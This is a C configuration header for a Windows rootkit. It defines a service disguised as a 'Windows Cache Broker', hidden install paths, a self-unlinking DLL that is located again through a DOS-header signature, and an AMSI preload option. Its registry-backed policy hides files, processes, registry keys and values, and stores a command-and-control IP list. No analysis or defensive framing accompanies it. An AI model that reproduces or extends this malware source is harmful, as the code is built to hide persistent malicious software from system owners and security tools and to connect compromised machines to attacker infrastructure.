#ifndef _CONFIG_H
#define _CONFIG_H

#define RK_VERSION "1.1"
#define MAGIC_PREFIX L"wincache_"
#define HIDE_LEAF L"WinCache"
#define HIDE_PATH L"C:\\ProgramData\\WinCache"
#define RK_SERVICE_NAME L"wincache_rk"
#define RK_SERVICE_DISPLAY L"Windows Cache Broker"
#define RK_SERVICE_DESCRIPTION L"Provides local application cache indexing."

#define RK_SERVICE_FILENAME L"wincache_Service.exe"
#define RK_DLL_FILENAME L"wincache_Dll.dll"
#define RK_SERVICE_PATH HIDE_PATH L"\\" RK_SERVICE_FILENAME
#define RK_DLL_PATH HIDE_PATH L"\\" RK_DLL_FILENAME
#define RK_PIPE L"\\\\.\\pipe\\wincache_rk"
#define RK_UNINSTALL 0x0
#define RK_PRELOAD_AMSI 0

/* DOS-header marker: 8-byte signature at main-module +0x28, HMODULE at +0x30.
   Lets the service/uninstaller find our DLL after it is unlinked from the PEB. */
#define RK_HEADER_OFFSET 0x28
#define RK_HEADER_SIG 0x000000004B524357ULL /* "WCRK" */
#define RK_HEADER_SIZE 20
#define RK_HEADER_UNLOAD_RVA_OFFSET 0x38

/* ---- Runtime policy block (HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters) ----
   Registry-backed runtime policy (replaces the old driver IOCTL configuration):
   hidden paths / images / registry keys+values, C2 address list, protected
   image whitelist, global on/off and deny-access switch. */
#define RK_CONFIG_KEY L"SYSTEM\\CurrentControlSet\\Services\\" RK_SERVICE_NAME L"\\Parameters"
#define RK_CONFIG_VALUE_STATE       L"State"        /* REG_DWORD 1/0 */
#define RK_CONFIG_VALUE_DENY        L"DenyAccess"   /* REG_DWORD 1/0 */
#define RK_CONFIG_VALUE_HIDEPATHS   L"HidePaths"    /* REG_MULTI_SZ full paths */
#define RK_CONFIG_VALUE_HIDEIMAGES  L"HideImages"   /* REG_MULTI_SZ image names (glob) */
#define RK_CONFIG_VALUE_HIDEREGKEYS L"HideRegKeys"  /* REG_MULTI_SZ names/paths */
#define RK_CONFIG_VALUE_HIDEREGVALUES L"HideRegValues"
#define RK_CONFIG_VALUE_TRUSTED     L"TrustedImages"
#define RK_CONFIG_VALUE_C2IPS       L"C2Ips"        /* REG_MULTI_SZ IPv4/IPv6 */

#endif
